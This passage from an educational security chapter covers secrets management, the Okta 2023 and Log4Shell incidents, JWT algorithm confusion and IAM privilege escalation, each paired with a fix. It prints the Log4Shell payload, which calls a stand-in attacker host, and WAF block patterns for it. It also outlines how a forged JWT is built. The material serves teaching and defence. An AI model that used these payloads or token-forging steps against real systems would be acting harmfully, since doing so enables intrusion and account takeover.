- The *External Secrets Operator* (an *operator* is a program that automates running a particular piece of software on Kubernetes) copies secrets from Vault or AWS into Kubernetes Secrets automatically.
- Fields: `kind: ExternalSecret`; `refreshInterval: 1h` (re-sync every hour, so rotations are picked up); `secretStoreRef` (which backend to read from; `ClusterSecretStore` named `vault-backend`); `target.name` (the Kubernetes Secret to create); `data[].secretKey` / `remoteRef.key` / `property` (which field to pull from which path in Vault).
- The app then reads it as an environment variable or a *volume mount* (the secret appearing as a file in the pod).

**Anti-pattern vs correct patterns** — The point: secrets should come from a managed store, be fetched at run time, and rotate, rather than being baked into code or config.

*Note:* the closing comment says the app may read the Kubernetes Secret "as normal env var", which reintroduces the environment-variable exposure listed above; a volume mount is the safer choice. The AWS sample also uses `json.loads` without showing `import json`.

</details>

```python
# Anti-patterns (NEVER DO THESE):

# 1. Hardcoded in source code
DATABASE_PASSWORD = "MyProductionPassword123"  # Committed to Git → permanent breach

# 2. Environment variables (better but still wrong for sensitive secrets)
import os
db_password = os.environ["DATABASE_PASSWORD"]  
# Visible in: /proc/<pid>/environ, docker inspect, kubectl describe pod, CI logs

# 3. Config files without encryption
# config.yaml:
#   database:
#     password: plaintext-secret  # Often committed accidentally

# ──────────────────────────────────────────────────────────────

# Correct patterns:

# Pattern 1: Vault Agent Sidecar (Kubernetes)
# Vault agent writes secrets to a shared in-memory volume at /vault/secrets/
# Application reads from filesystem (ephemeral: not persisted, not in env)
with open('/vault/secrets/db_password') as f:
    db_password = f.read().strip()
# No Vault SDK needed in the application
# Vault agent handles: auth, secret fetch, renewal, rotation

# Pattern 2: AWS Secrets Manager (for AWS workloads)
import boto3

def get_secret(secret_name: str) -> dict:
    client = boto3.client('secretsmanager', region_name='us-east-1')
    # IAM role (from EC2 instance profile or EKS IRSA) authorizes this call
    response = client.get_secret_value(SecretId=secret_name)
    return json.loads(response['SecretString'])

db_creds = get_secret('prod/products-service/database')
db_password = db_creds['password']
# Cache in memory; reload on rotation events via EventBridge

# Pattern 3: Kubernetes Secrets with sealed-secrets or External Secrets Operator
# External Secrets Operator syncs from Vault/AWS Secrets Manager → k8s Secret
# apiVersion: external-secrets.io/v1beta1
# kind: ExternalSecret
# spec:
#   refreshInterval: 1h         ← Re-sync from Vault every hour (handles rotation)
#   secretStoreRef:
#     kind: ClusterSecretStore
#     name: vault-backend
#   target:
#     name: products-db-secret  ← k8s Secret name
#   data:
#     - secretKey: password
#       remoteRef:
#         key: secret/products-service/database
#         property: password

# The application reads from the Kubernetes Secret as normal env var or volume mount
# External Secrets Operator handles Vault auth and secret sync transparently
```

---

## Real-World Examples

### Okta 2023 Breach: How Contained Blast Radius Prevents Catastrophe

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Real-world example / case study** — A true event analysed to extract lessons. Studying real incidents shows how small design mistakes combine into big failures.

**Okta** — A company whose product is an *identity provider*: businesses use it so their employees log in once (single sign-on, SSO) and gain access to many other applications. Because it sits in front of many companies' systems, a break-in at Okta is dangerous to all its customers. *(identity provider explained fully in "Learning Objectives" above)*

**Breach / threat actor** — A *breach* is unauthorised access to systems or data. A *threat actor* is whoever carries out an attack (a criminal gang, an individual, a state).

**Blast radius** — How far damage spreads from one compromised part. Small radius equals contained problem. *(explained fully in "Learning Objectives" above)*

**Customer support system / support ticket** — The tool in which a company's help staff handle customer problems. A *ticket* is one customer's case, with attachments.

**Service account** — A non-human account used by a program or system to access other systems. Because nobody logs in as it, it often has broad, long-lived rights and weak monitoring, making it a favourite target.

**HAR file (HTTP Archive)** — A recording of everything a browser sent and received during a session, saved as a file. Support staff ask customers for one to debug a problem. It captures all HTTP traffic, *including cookies and tokens* that prove a login.

**Session token / cookie** — A *cookie* is a small piece of data a website stores in your browser; a *session token* in it proves you are logged in. Anyone who copies it can act as you (this is *session hijacking*). It does not need your password.

**Impersonate** — Pretend to be someone else, using their credentials or token.

**Admin user** — A user with powerful rights to change settings and manage others. Impersonating a customer's admin gives the attacker control of that customer's Okta.

**Integrated applications** — Other software linked to Okta for login. Hijacking Okta access can open all of them.

**The five architectural failures**
- *Tokens in support files* — HAR files should have tokens stripped automatically (*sanitisation*: removing sensitive parts), or be analysed by software rather than people.
- *Long-lived session tokens* — a stolen token that lasts days or weeks gives long access; admin sessions should last 15 to 30 minutes.
- *No contextual anomaly detection* — a login from a new IP address (the numeric network address), new country, new device or odd hour should trigger re-checking. *Re-authentication* means asking the user to prove identity again.
- *Excessive service-account permissions* — violates the **principle of least privilege**: give the minimum access needed. Support agents should only see data for the case they are working on.
- *Delayed disclosure* — slow or understated public notice stops customers from taking protective action.

**What would have contained it**
- *Token binding / TLS channel binding* — tie a session token to the specific device or connection that received it, so that a copy used elsewhere is rejected. *Device fingerprint* is a combination of properties identifying a device.
- *Short-lived admin sessions and step-up authentication* — for sensitive actions require a fresh stronger proof. **MFA (Multi-Factor Authentication)** means proving identity with two or more different kinds of evidence (a password plus a code from your phone). *Step-up* means demanding it again at a risky moment.
- *Contextual authentication* — decisions that consider device, IP and location; an *anomaly score* is a number saying how unusual a request looks; high score leads to MFA, and failing it leads to *session revocation* (cancelling the session).
- *Least-privilege service accounts*, *HAR sanitisation*, and *customer-side detection*: customers raising real-time alerts on privileged admin actions such as *role changes*, *SSO config changes* (changing the single sign-on settings) and *app access grants*.

**Timeline note** — The chapter mentions a January 2022 breach too, which involved a third-party support contractor; the October 2023 incident is the focus.

</details>

Okta, the identity provider trusted by thousands of companies, suffered a breach in January 2022 (discovered later) and a larger breach in October 2023. The 2023 incident involved a threat actor accessing Okta's customer support system. They used a service account to access support tickets. Those tickets contained HAR files (HTTP Archive format) uploaded by customers for debugging — and some HAR files contained session tokens.

**What the attackers did:**
1. Compromised Okta's support system service account
2. Accessed HAR files from support tickets
3. Extracted session tokens from HAR files
4. Used session tokens to impersonate customers' admin users in Okta
5. From there: potentially access all applications the compromised companies integrated with Okta

**Architectural failures:**

```
Failure 1: Session tokens in support ticket files
  HAR files capture ALL HTTP traffic including cookies and tokens.
  Okta's support tooling should have stripped tokens from HAR files on upload.
  Or: HAR file analysis should be automated without human access to raw files.

Failure 2: Long-lived session tokens
  Stolen session tokens should expire quickly (15-30 minutes for admin sessions).
  Long-lived sessions (days/weeks) allow attackers prolonged access.

Failure 3: Lack of contextual anomaly detection
  Admin account suddenly logging in from a new IP, new country, new device,
  accessing new resources at unusual hours → should trigger re-authentication.
  Instead: session token valid → full access granted, no questions asked.

Failure 4: Excessive service account permissions
  The support system service account had access to all customer support data.
  Principle of least privilege: support agent should access only the specific
  customer's data they're actively working on.

Failure 5: Delayed breach disclosure
  Okta initially minimized the scope. Full extent disclosed weeks later.
  This prevented customers from taking timely remediation action.
```

**What would have contained the blast radius:**

```
1. Token binding: bind session tokens to device fingerprint (TLS channel binding).
   Stolen token ≠ valid token on different device.

2. Short-lived admin sessions: 15-30 minute timeout for privileged operations.
   Require step-up authentication (MFA re-prompt) for sensitive admin actions.

3. Contextual authentication: re-authenticate on device/IP/location change.
   Anomaly score → step-up MFA → if failed → session revocation.

4. Least-privilege service accounts: support system service account only reads
   tickets assigned to active support cases, not all tickets, not all data.

5. HAR sanitization: automated stripping of Authorization headers, cookies,
   tokens from HAR files before they reach any support agent or storage.

6. Customer-side detection: customers should have real-time alerting for
   privileged Okta admin actions (role changes, SSO config changes, app access grants).
```

### Log4Shell (CVE-2021-44228): Defense-in-Depth in Practice

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**CVE (Common Vulnerabilities and Exposures)** — A public ID number for a known security flaw. `CVE-2021-44228` is Log4Shell. *(explained fully in "Software Bill of Materials (SBOM)" above)*

**Log4j and logging** — *Logging* means a program writing down messages about what it is doing (errors, requests) to help debugging. *log4j* is the most common logging library for *Java* (a very widely used programming language in big companies). It is included in countless programs, often without teams realising.

**`${jndi:ldap://attacker.com/exploit}`** — The attack text. Log4j treated text of the form `${...}` as an instruction to look something up. *JNDI* (Java Naming and Directory Interface) is Java's lookup feature; *LDAP* (Lightweight Directory Access Protocol) is a protocol for querying directories of information. Here the lookup contacts the attacker's own server, which replies with code that the victim then runs. Simply getting the text into any logged field (such as a username or web-browser name) was enough.

**Outbound connection / arbitrary code execution** — The victim server itself makes the connection out. *Arbitrary code execution* (also *RCE, Remote Code Execution*) means an attacker can make your machine run any program they choose, the most severe kind of flaw.

**Defense-in-depth** — Stack several independent protections so that if one fails, others still catch the attack. Like a castle with a moat, wall, gate and inner guard.

**Layer 1: Egress filtering / default deny** — *Egress* is outgoing network traffic. *Egress filtering* blocks outgoing connections except to approved destinations. *Default deny* means everything is blocked unless allowed. Ports `389` and `636` are the standard numbered "doors" for LDAP and LDAP over TLS. If the app cannot reach out, the attack cannot fetch its payload.

**Layer 2: SBOM-based rapid triage** — With an inventory of ingredients, finding every affected service is a search. `grep "log4j-core" sbom.json` is a command that searches a file for lines containing that text (`grep` = search for text, the file is the SBOM). Organisations without inventories needed weeks of manual checking. *(SBOM explained fully in "Software Bill of Materials (SBOM)" above)*

**Layer 3: WAF rules** — A *WAF (Web Application Firewall)* inspects web requests and blocks suspicious ones. *AWS WAF*, *Cloudflare* and *ModSecurity* are WAF products. They released rules blocking text containing `${jndi:` and its *URL-encoded* variants (special characters replaced by `%` codes: `%24%7Bjndi%3A` is the same text, written so as to dodge simple filters). This is a quick stopgap, not a fix.

**Patch** — A software update that fixes a flaw.

**Layer 4: Container isolation** — *Containers* are isolated running packages. Hardening: *read-only root filesystem* (the program cannot modify its own files), *non-root user* (does not run with all-powerful rights), *no privilege escalation* (cannot gain more rights). *Network policies* restrict which other services a container can reach; a *VPC (Virtual Private Cloud)* is your private slice of a cloud provider's network. Even with RCE, the attacker is boxed in.

**Layer 5: Secret isolation** — Short-lived dynamic credentials from Vault expire after about an hour, so stolen ones are soon worthless. Static passwords stay valid. *(Vault and dynamic credentials explained fully in "6. Secrets Management with HashiCorp Vault" above)*

**Sandbox** — A restricted environment limiting what a program can do.

</details>

In December 2021, a critical vulnerability was discovered in log4j, the most widely used Java logging library. A single log message containing `${jndi:ldap://attacker.com/exploit}` could cause log4j to make an outbound LDAP connection and download/execute arbitrary code.

**The defense-in-depth layers that worked (for protected organizations):**

```
Layer 1: Network egress filtering (stopped many attacks)
  If the application cannot make outbound LDAP connections (port 389/636),
  the JNDI lookup fails silently → no RCE even with vulnerable log4j.
  Organizations with "default deny" egress rules were protected at this layer.

Layer 2: SBOM-based rapid triage (enabled fast remediation)
  Organizations with SBOMs identified all affected services in hours:
    grep "log4j-core" sbom.json → list of vulnerable services
  Others: weeks of manual audit across hundreds of microservices.

Layer 3: WAF rules (provided temporary protection before patches)
  AWS WAF, Cloudflare, and ModSecurity released rules within hours:
    Block requests containing: ${jndi:
    Block URL-encoded variants: %24%7Bjndi%3A
  Stopped the most common attack patterns while patching proceeded.

Layer 4: Container isolation (limited blast radius if exploited)
  Containers with: read-only root filesystem, non-root user, no privilege escalation.
  Even if RCE succeeded: attacker inside a sandboxed container, not the host.
  Network policies: container can only reach specific services (not the entire VPC).

Layer 5: Secret isolation (limited credential theft if container compromised)
  Dynamic credentials (Vault): credentials expire in 1 hour.
  Even if attacker steals a database password: expires before they can do much.
  Static passwords: attackers have them permanently after the breach.
```

---

## Failure Scenarios

### Scenario 1: JWT Algorithm Confusion Attack

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Failure scenario** — A story of how something went wrong, used to learn the mechanics of the failure and its fix.

**Fintech** — "Financial technology": companies that provide money-related services via software, such as payments and lending.

**IdP / RS256 / JWKS endpoint / public key** — The *identity provider* signs tokens with a private key using the RS256 recipe; the matching *public key* is published at a *JWKS endpoint* so anybody can verify tokens. A public key is designed to be public. *(each explained fully in "2. JWT: Structure, Validation, and Vulnerabilities" above)*

**`/.well-known/jwks.json`** — A conventional address where an identity provider publishes its keys. `.well-known` is a standard folder name for such discovery files.

**Security researcher** — A person who looks for flaws, often legally, to report them so they are fixed (the "good" kind of hacker).

**HS256 / HMAC-SHA256** — A *symmetric* signing recipe: one shared secret both signs and verifies. HMAC mixes the secret with the data and hashes it with SHA-256. *(explained fully in "JWT Attack Vulnerabilities" above)*

**Algorithm confusion attack (step by step)** — The attacker downloads the public key, builds a token whose header claims HS256, signs it using the public key's bytes as the secret, and sends it. The flawed library sees "HS256", and verifies with the only key it has (the public one), which matches. Result: a forged token, accepted, for any user including admins.

**Impersonate** — Act as another user.

**Root cause** — The deepest reason for a failure. Here: `jwt.decode(token, public_key)` omitted `algorithms=`, so the library obeyed the token's claim. (Modern libraries such as recent PyJWT versions refuse to decode without an explicit `algorithms` argument, precisely to prevent this.)

**Fix code** — `algorithms=["RS256"]` is a Python list holding the only accepted recipe; `audience=` and `issuer=` also pin who the token must be for and from. `# WRONG` and `# CORRECT` are comments. *(parameters explained fully in "The Five Critical JWT Validation Steps" above)*

</details>

**Context:** Mid-size fintech company. Their API accepts JWTs signed by their IdP using RS256 (RSA private key). The JWKS endpoint is public.

**What Happened:**

A security researcher discovered the API's JWT validation middleware accepted any algorithm the token claimed. The JWKS endpoint was at `https://auth.company.com/.well-known/jwks.json`. The public key was available.

The researcher:
1. Downloaded the public key (RS256, public key — this is designed to be public)
2. Crafted a JWT with: `{"alg": "HS256"}` in the header, arbitrary claims in payload
3. Signed the JWT with HMAC-SHA256 using the public key bytes as the secret
4. Sent the crafted JWT to the API

The API's JWT library verified HS256 signatures using... the public key (which it had fetched for RS256 verification). Since the researcher had signed with the same public key bytes, verification passed. The researcher could impersonate any user including admins.

**Root Cause:** The JWT library was called as `jwt.decode(token, public_key)` without specifying `algorithms=`. The library honored the token's claimed algorithm and verified accordingly.

**Fix:**

```python
# WRONG: library infers algorithm from token header
claims = jwt.decode(token, public_key)

# CORRECT: explicit algorithm allowlist
claims = jwt.decode(
    token,
    public_key,
    algorithms=["RS256"],  # Only RS256 accepted, period
    audience="api.example.com",
    issuer="https://auth.example.com",
)
```

---

### Scenario 2: Overly Permissive IAM Role — Privilege Escalation

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**IAM (Identity and Access Management)** — A cloud provider's system for defining identities (users and programs) and what each is permitted to do. **IAM role** — an identity a program can assume, with attached permissions.

**AWS, S3, DynamoDB, RDS, EC2, VPC** — Amazon cloud services. *AWS* (Amazon Web Services) is the platform. *S3* stores files ("objects") in containers called *buckets*; here product images. *DynamoDB* is a managed NoSQL (non-table-style) database. *RDS* is a managed relational database service. *EC2* offers virtual servers. *VPC* is your private network inside AWS.

**E-commerce platform / catalog / microservice** — An online shop; the *catalog* is its list of products; the *products microservice* is the small program that manages it.

**Privilege escalation** — Starting with limited rights and ending with more, for instance by exploiting an overly generous permission.

**Path traversal vulnerability** — A flaw where an attacker supplies a file path containing `../` (go up a folder) to reach files they should not. Here it led to *arbitrary code execution* (running attacker-chosen commands) inside the container.

**IAM policy JSON**
- `Version: "2012-10-17"` — the version of the policy language (a fixed date-string, not when you wrote it).
- `Statement` — a list of permission statements.
- `Effect: "Allow"` — grants (rather than denies).
- `Action: "*"` — *every* possible action. The wildcard `*` means "anything".
- `Resource: "*"` — on every resource. Together this is full administrator access.
- `←` text — a teaching annotation (not valid JSON).

**Why it was dangerous (the attack steps)** — With full rights the attacker:
1. `iam:CreateAccessKey` — created permanent login keys for themselves (*persistence*: lasting access).
2. `ec2:DescribeInstances` — listed every server (*reconnaissance*: mapping the target).
3. `s3:GetObject` on all buckets — downloaded data, including customers' *PII* (Personally Identifiable Information: names, addresses, anything identifying a person).
4. `rds:DescribeDBInstances` — found the databases.
5. `secretsmanager:GetSecretValue` — read stored passwords.
Action names have the form `service:Operation`.

**The fix: least privilege** — Only the exact actions on the exact resources:
- `s3:GetObject` and `s3:PutObject` (read and write files) only for the bucket `product-images-bucket`; `/*` means every object in it.
- `dynamodb:GetItem`, `PutItem`, `UpdateItem`, `Query` only on table `Products`.
- **ARN (Amazon Resource Name)** — Amazon's unique address for a resource, e.g. `arn:aws:s3:::product-images-bucket/*` and `arn:aws:dynamodb:us-east-1:123456789:table/Products` (region `us-east-1`, then the account number; real ones have 12 digits).
- `//` — a comment marker in this display. Real JSON has no comments.

**Blast radius** — With the fixed role, a compromised product service can only touch product images and the catalog. *(explained fully in "Learning Objectives" above)*

</details>

**Context:** E-commerce platform on AWS. A products microservice needs to read from S3 (product images) and write to DynamoDB (product catalog).

**What Happened:**

The products-service IAM role was created with:

```json
{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Action": "*",           ← "Administrator access is easier to start with"
    "Resource": "*"
  }]
}
```

The products-service had a path traversal vulnerability (fixed later). An attacker exploited it to run arbitrary code inside the container. With the container's IAM role having `Action: *`, the attacker:

1. Called `iam:CreateAccessKey` → created permanent credentials for themselves
2. Called `ec2:DescribeInstances` → mapped the entire VPC
3. Called `s3:GetObject` on all buckets → downloaded customer PII data
4. Called `rds:DescribeDBInstances` → found database endpoints
5. Called `secretsmanager:GetSecretValue` → retrieved database passwords

**Fix:**

```json
// Correct: minimum permissions for products-service
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Action": ["s3:GetObject", "s3:PutObject"],
      "Resource": "arn:aws:s3:::product-images-bucket/*"
    },
    {
      "Effect": "Allow",
      "Action": [
        "dynamodb:GetItem",
        "dynamodb:PutItem",
        "dynamodb:UpdateItem",
        "dynamodb:Query"
      ],
      "Resource": "arn:aws:dynamodb:us-east-1:123456789:table/Products"
    }
  ]
}
// If products-service is compromised: attacker can only read/write product images
// and product catalog. Cannot: read other services' data, access secrets,
// escalate privileges, or map the infrastructure.
```

---

## Performance Considerations

### JWT Validation Overhead

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Overhead** — Extra work or time a feature costs on top of the main task. "JWT validation overhead" is how much slower each request is because we check the token.

**Millisecond (ms)** — One thousandth of a second (0.001 s). `<0.01ms` means "less than 10 microseconds". A *microsecond* is a millionth of a second. A blink is about 100 to 400 ms, so 1 to 2 ms is imperceptible to a person but adds up when millions of requests are handled.

**Timing breakdown** — A list of how long each step takes:
- *Base64URL decode* — turning the token text back into bytes. Tiny.
- *JSON parse* — reading the structured text into values a program can use. Tiny.
- *Signature verification* — the mathematical check, the costly part.
- *Claims validation* — comparing `exp`, `aud`, `iss`. Trivial.

**RS256 (2048-bit)** — RSA signature recipe with a 2048-bit key (a number about 617 digits long). "2048-bit" is the key size; larger is stronger and slower.

**ES256 (P-256)** — ECDSA signing using elliptic curves, with the P-256 curve; a different mathematical family. Keys and signatures are much smaller than RSA's at equal strength.

**HS256** — HMAC with SHA-256; symmetric and the fastest, but the shared secret has to be distributed to every verifier ("secret distribution problem") and every verifier can forge tokens. *(explained fully in "JWT Attack Vulnerabilities" above)*

**JWKS fetch (cache miss)** — Downloading the identity provider's public keys over the network takes 50 to 200 ms, far more than the check itself, so keys must be cached. *Cache hit* = answer found in the saved copy (fast); *cache miss* = not found, so the slow fetch is needed.

**In-memory cache with a 5-minute TTL** — Keep the keys in the program's memory and let them expire after 300 seconds (*TTL*, time to live). Refresh immediately if a token names an unknown `kid` (the issuer may have rotated keys), but limit the refresh rate so an attacker cannot flood you with random `kid`s (a *DoS*, denial-of-service).

**OPA policy evaluation** — How long the policy engine takes to decide. Simple RBAC rules take under 1 ms; complex ABAC rules that join large datasets take 2 to 10 ms. *Partial evaluation* means pre-computing the parts of the policy that do not depend on the request, so only the remainder runs per request. *(OPA explained fully in "4. Open Policy Agent (OPA): Decoupled Policy Enforcement" above)*

**Total with hit / with miss** — 1 to 2 ms normally; 50 to 200 ms for the rare first request after a restart or key rotation.

*Note:* in practice RSA signature *verification* is usually faster than ECDSA verification (RSA verification takes tens of microseconds on modern CPUs); it is RSA *signing* that is slow, and ECDSA signing that is fast. The text's figures give the right idea (all of these are small compared with the network call) but the ordering of RS256 versus ES256 for verification can be the other way round; ES256's real advantages are smaller keys and tokens.

</details>

```
JWT validation timing breakdown:
  Base64URL decode:     <0.01ms
  JSON parse:           <0.1ms
  Signature verification:
    RS256 (2048-bit):   0.5-1.5ms    (RSA verification)
    ES256 (P-256):      0.1-0.5ms    (ECDSA: faster, smaller keys)
    HS256:              <0.05ms      (HMAC: very fast, but symmetric = secret distribution problem)
  Claims validation:    <0.01ms
  JWKS fetch (cache miss): 50-200ms  (network call to IdP — must be cached!)
  
  Total with cache HIT: 1-2ms (RS256) or 0.5-1ms (ES256)
  Total with cache MISS: 50-200ms (first request after startup or key rotation)
  
  Cache strategy: in-memory JWKS cache with 5-minute TTL
  Refresh on kid-not-found (key rotation), with rate limiting on refreshes
  (prevent DoS via unknown kid flood)

OPA policy evaluation:
  Simple RBAC policy: <1ms
  Complex ABAC with data joins: 2-10ms
  With policy caching: <0.5ms (partial evaluation for common cases)
```

### Token Size Impact

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Byte, KB, MB** — A *byte* is the unit of data size that holds one character of text such as `a`. A *kilobyte (KB)* is about a thousand bytes; a *megabyte (MB)* about a million. A 300 to 600 byte token is about half a page of text; a 5 KB token is about five.

**Bandwidth** — How much data can pass through a connection per second. `MB/s` means megabytes per second.

**RPS (requests per second)** — How many requests a service handles each second. `10K RPS` is ten thousand per second.

**The arithmetic** — Every request carries the token in a header, so 5 KB × 10,000 requests per second = 50,000 KB/s = 50 MB/s of nothing but headers, which is a significant load on networks and servers. A 500-byte token under the same load costs only 5 MB/s.

**`Authorization: Bearer <token>`** — The HTTP header that carries a token. "Bearer" means whoever holds (bears) it is treated as authorised.

**Claims and why they bloat** — A token with many roles and permissions embedded grows large, since every claim adds text.

**Recommendation** — Keep tokens under 1 KB, include only essentials (`sub`, `email`, `roles[]` list, `tenant_id`, `exp`, `aud`, `iss`), and look up detailed permissions separately.

**Opaque token / reference token** — A token that is just a random string with no readable content; the server keeps what it means in its own storage. Pros: tiny, can be cancelled instantly, nothing sensitive visible. Con: someone has to look it up each time.
- *Analogy:* a cloakroom ticket: the number means nothing by itself; the attendant knows which coat it matches.

**Token introspection** — A standard call to the identity provider asking "is this opaque token valid, and what does it contain?". Costs 50 to 100 ms over the network, or 1 to 2 ms if answered from Redis (a fast in-memory database used as a cache).

**Sensitive claims / regulatory compliance** — *Sensitive claims* are facts you do not want exposed in a readable token. *Regulatory compliance* means obeying laws and industry rules (for example about health or payment data); some require tighter control than self-contained tokens give.

**Admin tokens** — Powerful tokens, worth the extra lookup cost for instant revocation.

</details>

```
JWT size comparison:
  Access token (typical claims): 300-600 bytes
  With many roles/permissions in token: 2-5 KB
  
  Impact on HTTP: Every request includes Authorization: Bearer <token>
  At 5KB token, 10K RPS: 50 MB/s just in authorization header bandwidth
  
  Recommendation:
    Keep tokens < 1KB (include only: sub, email, roles[], tenant_id, exp, aud, iss)
    Don't embed full permission lists in tokens — query permissions separately
    Use opaque reference tokens for sensitive claims (token introspection)
    
  Opaque tokens: token = random string; permissions stored server-side
  Pro: small token, instant revocation, no sensitive data in token
  Con: requires token introspection call (50-100ms) or Redis lookup (1-2ms)
  Use for: admin tokens, highly sensitive operations, regulatory compliance
```

---

## Trade-offs

### Authentication Mechanism Comparison

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Trade-off** — A choice where gaining one benefit costs you another (speed versus safety, simplicity versus flexibility). No option is best everywhere; engineering is picking the best fit.

**Comparison table** — Rows are options; columns are criteria (use case, security, scalability, complexity). *Scalability* means how well it keeps working as users and traffic grow; *complexity* means how hard it is to build and operate.

**Session cookie** — The classic approach: after login the server creates a *session* (a record in its own storage saying "this user is logged in") and gives the browser a *cookie* (small stored data) with a random id. Each request sends the cookie; the server looks it up. *Server-side state* means the server remembers things. Pros: revoke instantly by deleting the record. Con: you need a shared *session store* (a database, often Redis) that every server can reach.

**JWT access token** — Self-contained: the signed token carries the facts, so any service can check it without asking anyone ("stateless"). Con: cannot be cancelled before expiry unless you keep a *blocklist* (a list of cancelled tokens).

**Opaque token** — A random reference looked up on the server each time: easy to revoke, but each request needs an *introspection* call (a network round trip to check it), so it scales less well.

**mTLS** — Mutual TLS: both sides prove identity with certificates; very strong, but needs *PKI infrastructure* (the machinery that issues and renews certificates), so it is more work to run. *(explained fully in "Prerequisites" above)*

**API key** — A long-lived random string identifying a developer or partner. Very simple to validate but, being static and long-lived, if it leaks it is valid until someone notices. Security is rated Low-Medium.

**Stateless vs stateful** — *Stateless* means the server remembers nothing between requests; *stateful* means it does.

**Table ratings (Low, Medium, High, Very High)** — Qualitative rankings (the authors' judgement) for each criterion.

**Use case** — The situation each mechanism fits best, such as traditional web apps, APIs and microservices, admin access, service-to-service, partner APIs.

</details>

| Mechanism | Use Case | Security | Scalability | Complexity |
|---|---|---|---|---|
| Session cookies | Traditional web apps | High (server-side state, easy revocation) | Medium (requires session store) | Low |
| JWT (access token) | APIs, microservices | Medium (cannot revoke without blocklist) | High (stateless, any service validates) | Medium |
| Opaque token | Admin access, sensitive ops | High (server-side, easy revocation) | Low (requires introspection call per request) | Medium |
| mTLS | Service-to-service | Very high (crypto identity) | High (PKI infrastructure) | High |
| API key | Developer/partner APIs | Low-Medium (static, long-lived) | High (simple validation) | Very Low |

### Authorization Architecture Comparison

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Authorization architecture** — Where and how permission decisions are made in a system. The table compares four designs.

**JWT claims** — Put roles in the token; services read them directly. Pros: no database or cache call, very fast. Cons: you cannot revoke until the token expires, and the roles may be *stale* (out of date). Best for simple RBAC with user roles.

**Database RBAC** — Look up the user's roles and permissions in a database on each request (with caching). Pros: always current and *auditable* (the history of who could do what is recorded). Con: a database call per request, so caching is needed. Best for complex permissions and multi-tenant systems. *(multi-tenant explained fully in "RBAC Data Model" above)*

**OPA sidecar** — Run a policy engine next to each service; rules written as code. Pros: decoupled, consistent, testable. Cons: setup effort, and engineers must learn Rego. Best for complex policies and compliance requirements. *(OPA, Rego and sidecar explained fully in "4. Open Policy Agent (OPA): Decoupled Policy Enforcement" above)*

**Service-mesh authorization** — Let the mesh's proxies enforce "service X may call service Y" without changing application code. Pros: zero code, infrastructure-level. Con: limited expressiveness (it cannot express rich business rules). Best for simple service-to-service allow/deny. *(service mesh and Istio explained fully in "Prerequisites" and "Implementing Zero-Trust in Microservices" above)*

**Compliance requirements** — Rules imposed by laws or standards that a system must demonstrably follow.

**Pros / cons** — Advantages and disadvantages.

**Expressiveness** — How rich and subtle a rule you can state.

</details>

| Approach | Pros | Cons | Best For |
|---|---|---|---|
| JWT claims | No DB/cache call, fast | Can't revoke, stale permissions | Simple RBAC, user roles |
| Database RBAC | Real-time, auditable | DB call per request (cache needed) | Complex permissions, multi-tenant |
| OPA sidecar | Decoupled, policy-as-code | Setup complexity, Rego learning curve | Complex policies, compliance requirements |
| Service-mesh AuthZ | Zero-code, infrastructure-level | Limited expressiveness | Service-to-service allow/deny |

---

## Production Considerations

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Production** — The live system that real customers use, as opposed to *development* (where engineers experiment) and *staging* (a rehearsal copy). Mistakes in production affect real people and money, so it demands extra care.

**Allowlist of algorithms** — A fixed list of signing recipes you accept (`algorithms=["RS256"]`); never let the token choose. *(explained fully in "The Five Critical JWT Validation Steps" above)* **Vulnerability class** — a family of bugs with one cause; this one rule closes the whole family.

**`aud` and `iss` claims; confused deputy; cross-IdP substitution** — `aud` says which service a token is for; `iss` says who issued it. Checking `aud` stops a token for service A working on B (*confused deputy*). Checking `iss` stops a token from a different identity provider being accepted (*substitution*). *(explained fully in "JWT Attack Vulnerabilities" above)*

**Short expiry / token introspection / blocklist** — Access tokens should live 15 to 60 minutes. If you need to cancel one early: *introspection* (asking the issuer if an opaque token is still valid) or a *blocklist* (a Redis list of cancelled token ids checked on each request). *(explained fully in "Token Size Impact" above)*

**Secrets manager** — A product (HashiCorp Vault, AWS Secrets Manager, GCP Secret Manager, i.e. Google Cloud's equivalent) that stores and delivers secrets safely. An *environment variable* can be exposed in *process listings* (the list of running programs and their settings), *pod descriptions* (Kubernetes details), *CI/CD logs* (records of automated builds) and *`docker inspect`* output (a Docker command that shows a container's details). *(explained fully in "6. Secrets Management with HashiCorp Vault" above)*

**Dynamic database credentials** — Vault creates a unique password per service instance that expires in an hour (1-hour TTL). A leaked one stops working by itself; a static password stays valid until someone manually changes it. *(explained fully in "Dynamic Secrets: Database Credentials" above)*

**Break-glass procedure** — A controlled emergency route to elevated access: a time-limited role (for example 2 hours) that needs manager approval and is recorded. It is better than permanent admin rights, which are a standing risk. `expires_at` in `user_roles` is the column that makes a role expire. *(see "RBAC Data Model" above)*

**Audit trail / immutable** — A tamper-proof record of who did what and when. *Immutable* means it cannot be edited or erased after writing.

**SBOM per container image** — Generate an inventory of components when each image is built, and store it with the image in the registry (the image store). When a flaw like Log4Shell appears, you search the inventories: hours, not weeks. *(explained fully in "Software Bill of Materials (SBOM)" above)*

